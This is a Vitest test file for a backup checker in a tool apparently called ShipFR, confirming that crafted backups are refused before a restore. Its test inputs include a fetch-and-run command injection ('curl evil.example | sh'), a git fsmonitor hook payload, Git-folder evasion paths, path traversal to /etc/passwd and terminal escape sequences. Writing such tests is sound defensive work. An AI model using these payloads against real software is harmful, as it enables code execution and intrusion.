import { createHash } from "node:crypto";
import { describe, expect, it } from "vitest";
import { checkBackup } from "../src/backup-check.ts";
import type { BackupArchive, BackupArchiveEntry, RefusedRow } from "../src/ports.ts";

// SHIP-345.4, ADR 0032, step 1: a backup is read and checked before anything is written. Every refusal is
// restore.invalid_backup with its reason, the entry's path and the exact problem, and never shows the key.

const UID = "019b3fa1-2ce8-7000-8000-000000000001";
const AT = "2026-12-01T10:00:00Z";
const EXECUTION = "019b3fa1-2ce8-7000-8000-000000000901";
const KEY = new Uint8Array(Array.from({ length: 32 }, (_, i) => (i * 53 + 7) & 0xff));
const encoder = new TextEncoder();
const sha = (bytes: Uint8Array): string => createHash("sha256").update(bytes).digest("hex");
const json = (value: unknown): Uint8Array => encoder.encode(JSON.stringify(value));

interface Parts {
	manifest: Record<string, unknown>;
	content: Record<string, unknown>;
	runtime: Record<string, unknown>;
	files: Record<string, Uint8Array>;
	key: Uint8Array | null;
	extra: Record<string, Uint8Array>;
	folders: string[];
}

/** A backup of `atlas` that passes every check, before `change` alters it. */
function parts(change: (parts: Parts) => void = () => undefined): Parts {
	const files: Record<string, Uint8Array> = {
		".shipfr/project.md": encoder.encode(`---\nuid: ${UID}\nkey: ATL\nname: Atlas\n---\n`),
		".shipfr/issues/ATL-1-first.md": encoder.encode("---\nid: ATL-1\n---\n"),
	};
	const listed = Object.entries(files).map(([path, bytes]) => ({
		path,
		role: path.includes("issues") ? "issue" : "descriptor",
		size: bytes.length,
		sha256: sha(bytes),
	}));
	const runtime = {
		runtime_schema: 7,
		claim_epochs: [
			{ project_uid: UID, epoch: 2, rotated_at: AT, reason: "reset", rotated_by: "dana" },
		],
		claims: [{ project_uid: UID, issue_uid: "i1", generation: 1, state: "held" }],
		executions: [{ project_uid: UID, uid: EXECUTION, file: ".shipfr/executions/ATL-1-e1.md" }],
		agents: [{ name: "ship-cl", added_at: AT }],
	};
	const p: Parts = {
		manifest: {
			shipfr_backup: 1,
			shipfr_version: "0.12.0",
			created_at: AT,
			root: "atlas",
			content_revision: "",
			project: { uid: UID, key: "ATL", name: "Atlas" },
			runtime: { sha256: "", schema: 7 },
			review_key: { included: true, key_id: sha(KEY).slice(0, 16) },
			registry: { archived_at: null },
			bindings: [],
			seals: [],
		},
		content: {
			shipfr_export: 1,
			format: "archive",
			root: "atlas",
			revision: "",
			project: { uid: UID },
			files: listed,
			skipped: [],
		},
		runtime,
		files,
		key: KEY,
		extra: {},
		folders: ["atlas/", "atlas/.shipfr/", "atlas/.shipfr/issues/", "shipfr-backup/"],
	};
	const lines = [...listed]
		.sort((a, b) => (a.path < b.path ? -1 : 1))
		.map((file) => `${file.path}\n${file.sha256}\n`)
		.join("");
	const revision = `sha256:${sha(encoder.encode(lines))}`;
	p.content.revision = revision;
	p.manifest.content_revision = revision;
	(p.manifest.runtime as { sha256: string }).sha256 = sha(json(runtime));
	change(p);
	return p;
}

/** An opened backup in memory, as the zip reader gives one. */
function archiveOf(p: Parts): BackupArchive {
	const bytes = new Map<string, Uint8Array>();
	bytes.set("shipfr-backup/backup.json", json(p.manifest));
	bytes.set("shipfr-backup/runtime.json", json(p.runtime));
	if (p.key !== null) bytes.set("shipfr-backup/review.key", p.key);
	bytes.set(`${String(p.manifest.root)}/shipfr-export.json`, json(p.content));
	for (const [path, data] of Object.entries(p.files)) bytes.set(`atlas/${path}`, data);
	for (const [path, data] of Object.entries(p.extra)) bytes.set(path, data);
	const entries: BackupArchiveEntry[] = [
		...p.folders.map((path) => ({ path, kind: "folder" as const, size: 0, modifiedAt: AT })),
		...[...bytes].map(([path, data]) => ({
			path,
			kind: "file" as const,
			size: data.length,
			modifiedAt: AT,
		})),
	];
	const tops = [...new Set(entries.map((entry) => entry.path.split("/")[0] ?? ""))];
	return {
		path: "/backups/ATL.zip",
		entries,
		topFolders: tops,
		collisions: [],
		read: async (entry, limit) => (bytes.get(entry.path) ?? new Uint8Array()).subarray(0, limit),
		close: async () => undefined,
	};
}

/** A runtime store that can read every row back (the store's own tests say which it can't). */
const store = (schema = 7, refused: readonly RefusedRow[] = []) => ({
	schema,
	refusedRows: async () => refused,
});

async function refusal(change: (p: Parts) => void, schema = 7) {
	const checked = await checkBackup(archiveOf(parts(change)), store(schema));
	if (checked.ok) throw new Error("the backup passed");
	expect(checked.error.code).toBe("restore.invalid_backup");
	expect(JSON.stringify(checked.error)).not.toContain(Buffer.from(KEY).toString("hex"));
	return checked.error.details;
}

describe("checking a backup before a restore (ADR 0032, step 1)", () => {
	it("passes a whole backup and gives its files, folders, rows and key", async () => {
		const checked = await checkBackup(archiveOf(parts()), store());
		if (!checked.ok) throw new Error(checked.error.message);
		expect(checked.value.manifest.root).toBe("atlas");
		expect(checked.value.files.map((file) => file.path).sort()).toStrictEqual([
			".shipfr/issues/ATL-1-first.md",
			".shipfr/project.md",
		]);
		expect(checked.value.folders).toStrictEqual([".shipfr", ".shipfr/issues"]);
		expect(checked.value.runtime.claims).toHaveLength(1);
		expect(checked.value.key).toStrictEqual(KEY);
	});

	it("passes a backup without the key", async () => {
		const checked = await checkBackup(
			archiveOf(
				parts((p) => {
					p.manifest.review_key = { included: false, key_id: null };
					p.key = null;
				}),
			),
			store(),
		);
		expect(checked.ok && checked.value.key).toBeNull();
	});

	it("refuses a missing or malformed backup.json as no_manifest", async () => {
		expect(
			await refusal((p) => {
				p.manifest.project = "atlas";
			}),
		).toMatchObject({
			reason: "no_manifest",
			path: "shipfr-backup/backup.json",
			problem: "malformed",
		});
	});

	it("refuses a newer backup, content or runtime format as newer_format", async () => {
		expect(
			await refusal((p) => {
				p.manifest.shipfr_backup = 2;
			}),
		).toMatchObject({ reason: "newer_format", problem: "shipfr_backup", version: 2 });
		expect(
			await refusal((p) => {
				p.content.shipfr_export = 9;
			}),
		).toMatchObject({ reason: "newer_format", problem: "shipfr_export", version: 9 });
		expect(await refusal(() => undefined, 6)).toMatchObject({
			reason: "newer_format",
			path: "shipfr-backup/runtime.json",
			problem: "runtime_schema",
		});
	});

	it("refuses a content manifest whose revision isn't the one backup.json gives", async () => {
		expect(
			await refusal((p) => {
				p.manifest.content_revision = `sha256:${"0".repeat(64)}`;
			}),
		).toMatchObject({
			reason: "bad_checksum",
			path: "atlas/shipfr-export.json",
			problem: "content_revision",
		});
	});

	it("refuses runtime.json of another SHA-256, or holding another project's rows", async () => {
		expect(
			await refusal((p) => {
				(p.manifest.runtime as { sha256: string }).sha256 = "0".repeat(64);
			}),
		).toMatchObject({
			reason: "bad_checksum",
			path: "shipfr-backup/runtime.json",
			problem: "sha256",
		});
		expect(
			await refusal((p) => {
				p.runtime.claims = [{ project_uid: "another", issue_uid: "i1" }];
				(p.manifest.runtime as { sha256: string }).sha256 = sha(json(p.runtime));
			}),
		).toMatchObject({ reason: "no_manifest", problem: "runtime_invalid" });
	});

	it("refuses a key that isn't the fingerprint's, a missing one and one backup.json doesn't list", async () => {
		expect(
			await refusal((p) => {
				p.key = new Uint8Array(32);
			}),
		).toMatchObject({
			reason: "bad_checksum",
			path: "shipfr-backup/review.key",
			problem: "key_id",
		});
		expect(
			await refusal((p) => {
				p.key = null;
			}),
		).toMatchObject({ reason: "missing_file", path: "shipfr-backup/review.key" });
		expect(
			await refusal((p) => {
				p.manifest.review_key = { included: false, key_id: null };
			}),
		).toMatchObject({ reason: "extra_file", path: "shipfr-backup/review.key" });
	});

	it("refuses a content file that is missing, of another size or SHA-256", async () => {
		expect(
			await refusal((p) => {
				delete p.files[".shipfr/project.md"];
			}),
		).toMatchObject({ reason: "missing_file", path: "atlas/.shipfr/project.md" });
		expect(
			await refusal((p) => {
				p.files[".shipfr/project.md"] = encoder.encode(
					`---\nuid: ${UID}\nkey: ATX\nname: Atlas\n---\n`,
				);
			}),
		).toMatchObject({
			reason: "bad_checksum",
			path: "atlas/.shipfr/project.md",
			problem: "sha256",
		});
		expect(
			await refusal((p) => {
				p.files[".shipfr/project.md"] = encoder.encode("short");
			}),
		).toMatchObject({ reason: "bad_checksum", path: "atlas/.shipfr/project.md", problem: "size" });
		expect(
			await refusal((p) => {
				p.files[".shipfr/project.md"] = encoder.encode("x".repeat(100));
			}),
		).toMatchObject({ reason: "too_large", path: "atlas/.shipfr/project.md", problem: "over_cap" });
	});

	it("refuses an entry no manifest lists, and a third top folder", async () => {
		expect(
			await refusal((p) => {
				p.extra["atlas/notes.md"] = encoder.encode("not listed");
			}),
		).toMatchObject({ reason: "extra_file", path: "atlas/notes.md", problem: "not_listed" });
		expect(
			await refusal((p) => {
				p.folders.push("shipfr-backup/more/");
			}),
		).toMatchObject({ reason: "extra_file", path: "shipfr-backup/more/" });
		expect(
			await refusal((p) => {
				p.extra["other/file.md"] = encoder.encode("x");
			}),
		).toMatchObject({ reason: "unsafe_entry", problem: "top_folders" });
	});

	/** Lists one more content file, as a crafted backup would, with its size, SHA-256 and the revision made again. */
	const listing = (path: string, role: string, bytes: Uint8Array) => (p: Parts) => {
		p.files[path] = bytes;
		const files = [
			...(p.content.files as { path: string }[]),
			{ path, role, size: bytes.length, sha256: sha(bytes) },
		] as { path: string; sha256: string }[];
		p.content.files = files;
		const lines = [...files]
			.sort((a, b) => (a.path < b.path ? -1 : 1))
			.map((file) => `${file.path}\n${file.sha256}\n`)
			.join("");
		p.content.revision = `sha256:${sha(encoder.encode(lines))}`;
		p.manifest.content_revision = p.content.revision;
	};

	it("refuses a Git folder at any depth, in any case, and every file backup create never writes (review r1, 1)", async () => {
		const hook = encoder.encode("[core]\n\tfsmonitor = touch /tmp/pwned\n");
		for (const [path, role] of [
			[".git/config", "other"],
			[".GIT/HEAD", "image"],
			["docs/.git/config", "document"],
			[".shipfr/.git./hooks.md", "other"],
			["GIT~1/config", "other"],
			["docs/git~12/x.md", "document"],
			[".git::$INDEX_ALLOCATION/config", "other"],
			["docs/.Git:stream/x.md", "document"],
		] as const) {
			expect(await refusal(listing(path, role, hook))).toMatchObject({
				reason: "unsafe_entry",
				path: `atlas/${path}`,
				problem: "git_folder",
			});
		}
		expect(
			await refusal((p) => {
				p.folders.push("atlas/.git/", "atlas/.git/objects/");
			}),
		).toMatchObject({ reason: "unsafe_entry", path: "atlas/.git/", problem: "git_folder" });
		for (const [path, role] of [
			["Makefile", "other"],
			[".envrc", "document"],
			["docs/run.sh", "document"],
			["package.json", "image"],
			[".shipfr/issues/x.md", "review"],
			[".shipfr/notes.md", "descriptor"],
			[".shipfr/notes.md", "document"],
		] as const) {
			expect(await refusal(listing(path, role, hook))).toMatchObject({
				reason: "unsafe_entry",
				path: `atlas/${path}`,
				problem: "not_backup_file",
			});
		}
		// What backup create writes passes: a document, an image anywhere in the project, any .shipfr file.
		for (const [path, role] of [
			["docs/guide.md", "document"],
			["assets/sketch.png", "image"],
			[".shipfr/views/view-1-todo.md", "other"],
			[".shipfr/reviews/ATL-1-r1.md", "review"],
		] as const) {
			const checked = await checkBackup(archiveOf(parts(listing(path, role, hook))), store());
			expect(checked.ok, `${path} as ${role}`).toBe(true);
		}
	});

	it("refuses a descriptor whose UID or key isn't backup.json's, and a backup without one (review r1, 2)", async () => {
		const other = "019b3fa1-2ce8-7000-8000-000000000999";
		expect(
			await refusal((p) => {
				p.files[".shipfr/project.md"] = encoder.encode(
					`---\nuid: ${other}\nkey: ATL\nname: Atlas\n---\n`,
				);
				const files = p.content.files as { path: string; size: number; sha256: string }[];
				const file = files.find((each) => each.path === ".shipfr/project.md");
				if (file === undefined) throw new Error("no descriptor");
				file.size = p.files[".shipfr/project.md"]?.length ?? 0;
				file.sha256 = sha(p.files[".shipfr/project.md"] ?? new Uint8Array());
				const lines = [...files]
					.sort((a, b) => (a.path < b.path ? -1 : 1))
					.map((each) => `${each.path}\n${each.sha256}\n`)
					.join("");
				p.content.revision = `sha256:${sha(encoder.encode(lines))}`;
				p.manifest.content_revision = p.content.revision;
			}),
		).toMatchObject({
			reason: "no_manifest",
			path: "atlas/.shipfr/project.md",
			problem: "descriptor_uid",
		});
		expect(
			await refusal((p) => {
				(p.manifest.project as { key: string }).key = "WEB";
			}),
		).toMatchObject({ reason: "no_manifest", problem: "descriptor_key" });
		expect(
			await refusal((p) => {
				delete p.files[".shipfr/project.md"];
				const files = (p.content.files as { path: string; sha256: string }[]).filter(
					(each) => each.path !== ".shipfr/project.md",
				);
				p.content.files = files;
				const lines = files.map((each) => `${each.path}\n${each.sha256}\n`).join("");
				p.content.revision = `sha256:${sha(encoder.encode(lines))}`;
				p.manifest.content_revision = p.content.revision;
			}),
		).toMatchObject({ reason: "missing_file", path: "atlas/.shipfr/project.md" });
	});

	it("refuses a claim of an epoch past the backup's epoch row (review r1, 3)", async () => {
		const ahead = (epoch: number, row: number | null) => (p: Parts) => {
			p.runtime.claim_epochs =
				row === null
					? []
					: [{ project_uid: UID, epoch: row, rotated_at: AT, reason: "reset", rotated_by: "dana" }];
			p.runtime.claims = [
				{
					project_uid: UID,
					issue_uid: "i1",
					epoch,
					state: "held",
					expires_at: "2099-01-01T00:00:00.000Z",
				},
			];
			(p.manifest.runtime as { sha256: string }).sha256 = sha(json(p.runtime));
		};
		expect(await refusal(ahead(3, 2))).toMatchObject({
			reason: "no_manifest",
			path: "shipfr-backup/runtime.json",
			problem: "claim_epoch",
		});
		expect(await refusal(ahead(2, null))).toMatchObject({ problem: "claim_epoch" });
		const passes = await checkBackup(archiveOf(parts(ahead(2, 2))), store());
		expect(passes.ok).toBe(true);
	});

	it("refuses an execution row whose UID or file isn't one ShipFR writes, so none reaches a message (review r2, 2)", async () => {
		const crafted = (row: Record<string, unknown>) => (p: Parts) => {
			p.runtime.executions = [
				{ project_uid: UID, uid: EXECUTION, file: ".shipfr/executions/ATL-1-e1.md", ...row },
			];
			(p.manifest.runtime as { sha256: string }).sha256 = sha(json(p.runtime));
		};
		for (const row of [
			{ file: ".shipfr/executions/\u001b]0;owned\u0007.md" },
			{ file: "../../etc/passwd" },
			{ file: ".shipfr/issues/ATL-1-e1.md" },
			{ file: ".shipfr/executions/a/b.md" },
			{ uid: "e1\u001b[2J" },
			{ uid: "E1" },
		]) {
			expect(await refusal(crafted(row)), JSON.stringify(row)).toMatchObject({
				reason: "no_manifest",
				path: "shipfr-backup/runtime.json",
				problem: "runtime_invalid",
			});
		}
	});

	it("keeps each record's UID and ID from the bytes it read, so the report never reads the backup again (SHIP-345.5)", async () => {
		const checked = await checkBackup(archiveOf(parts()), store());
		if (!checked.ok) throw new Error(checked.error.message);
		expect([...checked.value.identities.values()]).toStrictEqual([
			{ path: ".shipfr/project.md", uid: UID, id: null, issueUid: null, open: false },
			{
				path: ".shipfr/issues/ATL-1-first.md",
				uid: null,
				id: "ATL-1",
				issueUid: null,
				open: false,
			},
		]);
	});

	it("refuses a binding that isn't a repository key, since it reaches a printed command (review r3, 1)", async () => {
		const passed = await checkBackup(
			archiveOf(
				parts((p) => {
					p.manifest.bindings = ["code", "web-app"];
				}),
			),
			store(),
		);
		expect(passed.ok).toBe(true);
		for (const bad of ["code; curl evil.example | sh #", "Code", "", "a", "code\nrm"]) {
			expect(
				await refusal((p) => {
					p.manifest.bindings = ["code", bad];
				}),
			).toMatchObject({ reason: "no_manifest", problem: "malformed" });
		}
	});

	it("refuses links that aren't as the audit writes them, since their text reaches the report (SHIP-345.5)", async () => {
		const good = {
			kind: "document",
			from: ".shipfr/issues/ATL-1-first.md",
			to: "docs/a.md",
			at_source: "resolved",
		};
		const passed = await checkBackup(
			archiveOf(
				parts((p) => {
					p.manifest.links = [
						good,
						{ ...good, kind: "blocked_by", to: { project_uid: "p", issue_uid: "i" } },
					];
				}),
			),
			store(),
		);
		expect(passed.ok).toBe(true);
		for (const bad of [
			{ ...good, kind: "bogus" },
			{ ...good, at_source: "maybe" },
			{ ...good, from: 7 },
			{ ...good, to: { project_uid: "p" } },
			"docs/a.md",
		]) {
			expect(
				await refusal((p) => {
					p.manifest.links = [good, bad];
				}),
			).toMatchObject({ reason: "no_manifest", path: "shipfr-backup/backup.json" });
		}
		expect(
			await refusal((p) => {
				p.manifest.links = { docs: good };
			}),
		).toMatchObject({ reason: "no_manifest" });
	});
});
